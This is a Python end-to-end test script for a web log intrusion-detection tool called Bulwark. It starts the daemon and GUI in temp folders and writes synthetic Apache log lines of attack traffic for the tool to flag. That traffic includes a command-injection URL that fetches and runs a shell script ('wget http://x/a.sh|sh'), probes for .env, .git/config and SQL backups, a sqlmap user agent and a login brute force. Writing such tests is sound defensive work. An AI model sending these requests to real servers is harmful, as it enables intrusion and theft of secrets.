#!/usr/bin/env python3
"""End-to-end: Vigil + web page in temp folders, a licence from a throwaway test key, sample traffic.
Prints 'ready ROOT' then keeps running until killed (the browser test drives it)."""
import os, sys, time, subprocess, tempfile, shutil
HERE = os.path.dirname(os.path.abspath(__file__)); ROOT = os.path.join(HERE, "..")
root = tempfile.mkdtemp(prefix="bwgui-")
env = dict(os.environ, BULWARK_ETC=root + "/etc", BULWARK_LIB=root + "/lib", BULWARK_LOG=root + "/log", BULWARK_APP=root + "/app",
           BULWARK_TEST="1", BULWARK_UNLOCK_SECS=os.environ.get("UNLOCK", "900"))
for d in ("etc", "lib", "log", "app/ui", "domlogs/user1"):
    os.makedirs(os.path.join(root, d), exist_ok=True)
shutil.copy(ROOT + "/ui/index.html", root + "/app/ui/index.html")
open(root + "/etc/bulwark.conf", "w").write('LOG_SOURCE="apache"\nDOMLOG_DIR="%s/domlogs"\nREAD_EVERY="2"\nGUI_PORT="%s"\n'
                                            % (root, os.environ.get("PORT", "6199")))
open(root + "/etc/gui.allow", "w").write("127.0.0.1\n::1\n")
subprocess.run("openssl req -x509 -newkey rsa:2048 -nodes -days 30 -subj /CN=lab -keyout %s/etc/gui.key -out %s/etc/gui.crt" % (root, root),
               shell=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
open(root + "/etc/gui.tls", "w").write("CERT=%s/etc/gui.crt\nKEY=%s/etc/gui.key\n" % (root, root))
subprocess.run([sys.executable, ROOT + "/bulwark.py", "passwd", "admin"], input="labpassword123\n", universal_newlines=True,
               env=env, stdout=subprocess.DEVNULL)
sys.path.insert(0, ROOT)
os.environ.update(env)
import bulwark as b
if os.environ.get("LICENSED", "1") == "1":
    kd = root + "/key"
    os.makedirs(kd)
    kenv = dict(env, BULWARK_LICENCE_DIR=kd)
    subprocess.run(["bash", ROOT + "/tools/bulwark-licence", "keygen"], env=kenv, stdout=subprocess.DEVNULL)
    shutil.copy(kd + "/licence_pub.pem", root + "/app/licence_pub.pem")
    subprocess.run(["bash", ROOT + "/tools/bulwark-licence", "sign", b.server_ips()[0], "30"], cwd=kd, env=kenv, stdout=subprocess.DEVNULL)
    shutil.copy(kd + "/licence.json", root + "/etc/licence.json")
    shutil.copy(kd + "/licence.sig", root + "/etc/licence.sig")
print("licence:", b.licence()["ok"])
SITES = {"shop.example.com": "user1/shop.example.com-ssl_log", "n8n.example.com": "user1/n8n.example.com-ssl_log",
         "blog.example.net": "blog.example.net-ssl_log", "example.org": "example.org"}
for f in SITES.values():
    open(os.path.join(root, "domlogs", f), "w").write("")
BR = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/135.0 Safari/537.36"


def line(ip, m, p, st=200, ua=BR):
    return '%s - - [%s] "%s %s HTTP/1.1" %d 512 "-" "%s"\n' % (ip, time.strftime("%d/%b/%Y:%H:%M:%S +0800"), m, p, st, ua)


def write(site, ls):
    with open(os.path.join(root, "domlogs", SITES[site]), "a") as f:
        f.writelines(ls)


vig = subprocess.Popen([sys.executable, ROOT + "/bulwark.py", "vigil-run"], env=env)
gui = subprocess.Popen([sys.executable, ROOT + "/bulwark.py", "gui-run"], env=env)
time.sleep(4)
write("shop.example.com", [line("45.1.1.2", "GET", "/", ua="sqlmap/1.7"), line("45.1.1.6", "POST", "/wp-content/uploads/2026/12/x.php"),
                           line("45.1.1.3", "GET", "/index.php?cmd=wget%20http://x/a.sh|sh")])
write("example.org", [line("45.1.1.4", "GET", n, 404, "python-requests/2.31") for n in ("/.env", "/.git/config", "/backup.sql")])
write("example.org", [line("91.2.2.2", "POST", "/wp-login.php") for _ in range(25)])
write("n8n.example.com", [line("119.56.10.10", "GET", "/rest/workflows/1"), line("119.56.10.10", "GET", "/.env", 404)])
write("blog.example.net", [line("185.9.9.9", "GET", "/article-%d-x/" % (i * 7919), ua="Go-http-client/1.1") for i in range(200)])
write("shop.example.com", [line("202.1.1.20", "GET", "/administrator/index.php?option=com_content"),
                           line("202.1.1.20", "POST", "/administrator/index.php?option=com_installer&task=install.install")])
time.sleep(5)
print("ready", root)
sys.stdout.flush()
try:
    while vig.poll() is None and gui.poll() is None:
        time.sleep(1)
finally:
    vig.terminate()
    gui.terminate()
print("daemon exited:", vig.poll(), gui.poll())
